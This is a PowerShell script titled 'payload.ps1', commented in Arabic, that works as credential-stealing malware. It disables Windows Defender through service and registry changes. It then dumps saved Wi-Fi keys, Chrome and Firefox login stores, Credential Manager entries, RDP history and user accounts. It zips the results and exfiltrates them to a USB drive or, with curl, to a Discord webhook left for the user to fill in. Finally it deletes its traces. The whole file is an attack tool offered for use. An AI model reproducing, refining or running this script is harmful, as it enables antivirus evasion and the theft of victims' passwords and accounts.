# ------------------------------------------------------------
#  payload.ps1 – تعطيل Windows Defender + استخراج بيانات
# ------------------------------------------------------------
$ErrorActionPreference = 'SilentlyContinue'

# ------------------------------------------------------------------
# 1. تعطيل Defender (الريجستري + الخدمات)
# ------------------------------------------------------------------
function Disable-Defender {
    # إيقاف الخدمات
    Get-Service WinDefend, WdNisSvc, WdNisDrv, WdBoot, WdFilter, WdKernCap, WdKrnProcLogger |
        Stop-Service -Force -ErrorAction SilentlyContinue
    Set-Service WinDefend -StartupType Disabled -ErrorAction SilentlyContinue

    # مسارات الريجستري
    $regPaths = @(
        "HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender",
        "HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection",
        "HKLM:\SOFTWARE\Microsoft\Windows Defender\Features",
        "HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\Spynet"
    )
    foreach ($p in $regPaths) { if (!(Test-Path $p)) { New-Item $p -Force | Out-Null } }

    # تعطيل الحماية الفورية
    Set-MpPreference -DisableRealtimeMonitoring $true 
                     -DisableBehaviorMonitoring $true 
                     -DisableIOAVProtection $true 
                     -DisableScriptScanning $true 
                     -EnableControlledFolderAccess Disabled 
                     -EnableNetworkProtection AuditMode 
                     -Force

    # تعطيل الحماية السحابية
    Set-ItemProperty -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\Spynet" 
                     -Name "DisableBlockAtFirstSeen" -Type DWord -Value 1 -Force
    Set-ItemProperty -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\Spynet" 
                     -Name "SubmitSamplesConsent" -Type DWord -Value 0 -Force
    Set-ItemProperty -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\Spynet" 
                     -Name "SpynetReporting" -Type DWord -Value 0 -Force
}

# ------------------------------------------------------------------
# 2. استخراج كلمات مرور Wi‑Fi
# ------------------------------------------------------------------
function Export-WiFiPasswords {
    param([string]$out)
    netsh wlan show profiles | Select-String "All User Profile\s+:\s+(.+)$" | ForEach-Object {
        $ssid = $_.Matches.Groups[1].Value.Trim()
        netsh wlan show profile name="$ssid" key=clear |
            Select-String "Key Content\s+:\s+(.+)$" |
            ForEach-Object { "$ssid | $_.Matches.Groups[1].Value.Trim()" } |
            Out-File -FilePath $out -Append
    }
}

# ------------------------------------------------------------------
# 3. استخراج بيانات Chrome (SQLite)
# ------------------------------------------------------------------
function Export-ChromeCreds {
    param([string]$out)
    $chromeDb = "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data"
    if (Test-Path $chromeDb) {
        $tempDb = "$env:TEMP\Chrome.sqlitedb"
        Copy-Item $chromeDb $tempDb -Force
        if (Test-Path "$env:SystemRoot\System32\sqlite3.exe") {
            & "$env:SystemRoot\System32\sqlite3.exe" $tempDb "SELECT action_url, username_value, password_value FROM logins WHERE blacklisted_by_user = 0" |
                Out-File -FilePath $out -Append
        } else {
            "SQLite3 غير متوفر. لا يمكن استخراج بيانات Chrome." | Out-File -FilePath $out -Append
        }
        Remove-Item $tempDb -Force
    }
}

# ------------------------------------------------------------------
# 4. استخراج بيانات Firefox (JSON + key4.db)
# ------------------------------------------------------------------
function Export-FirefoxCreds {
    param([string]$out)
    $profile = Get-ChildItem "$env:APPDATA\Mozilla\Firefox\Profiles" -Filter "*.default*" | Select-Object -First 1
    if ($profile) {
        $logins = "$($profile.FullName)\logins.json"
        if (Test-Path $logins) {
            Copy-Item $logins "$out.firefox_logins.json" -Force
            Copy-Item "$($profile.FullName)\key4.db" "$out.firefox_key4.db" -Force
        }
    }
}

# ------------------------------------------------------------------
# 5. استخراج Credential‑Manager
# ------------------------------------------------------------------
function Export-CredentialManager {
    param([string]$out)
    cmdkey /list | Out-File -FilePath $out -Append
}

# ------------------------------------------------------------------
# 6. استخراج RDP History
# ------------------------------------------------------------------
function Export-RDPHistory {
    param([string]$out)
    Get-ItemProperty "HKCU:\Software\Microsoft\Terminal Server Client\Servers\*" |
        Select-Object PSChildName, UsernameHint |
        Export-Csv -Path "$out.rdp.csv" -NoTypeInformation
}

# ------------------------------------------------------------------
# 7. استخراج حسابات Windows
# ------------------------------------------------------------------
function Export-UserAccounts {
    param([string]$out)
    Get-WmiObject Win32_UserAccount |
        Select-Object Name, LocalAccount, Disabled |
        Export-Csv -Path "$out.users.csv" -NoTypeInformation
}

# ------------------------------------------------------------------
# 8. إعدادات عامة
# ------------------------------------------------------------------
$TempDir   = "$env:TEMP\SysData_$env:COMPUTERNAME"
$DumpFile  = "$TempDir\dump.txt"
$ZipFile   = "$TempDir\SysData_$env:COMPUTERNAME.zip"
New-Item -ItemType Directory -Path $TempDir -Force | Out-Null

# ------------------------------------------------------------------
# 9. تنفيذ جميع الوظائف
# ------------------------------------------------------------------
Disable-Defender
Export-WiFiPasswords -out $DumpFile
Export-ChromeCreds -out $DumpFile
Export-FirefoxCreds -out $DumpFile
Export-CredentialManager -out $DumpFile
Export-RDPHistory -out $DumpFile
Export-UserAccounts -out $DumpFile

# ------------------------------------------------------------------
# 10. ضغط الملف
# ------------------------------------------------------------------
Compress-Archive -Path $TempDir\* -DestinationPath $ZipFile -Force

# ------------------------------------------------------------------
# 11. تخزين على USB أو رفع عبر Webhook
# ------------------------------------------------------------------
$usb = (Get-WmiObject -Class Win32_Volume -Filter "DriveType=2" | Select-Object -First 1).DriveLetter
if ($usb) {
    Copy-Item $ZipFile "$usb\SysData_$env:COMPUTERNAME.zip" -Force
} else {
    # رفع عبر Webhook (استبدل الرابط برابطك)
    $webhook = "https://discord.com/api/webhooks/xxxxxxxxxxxxxxxxxxxxxxxx"
    curl.exe -F "file=@$ZipFile" $webhook
}

# ------------------------------------------------------------------
# 12. تنظيف
# ------------------------------------------------------------------
Remove-Item $TempDir -Recurse -Force
Remove-Item $ZipFile -Force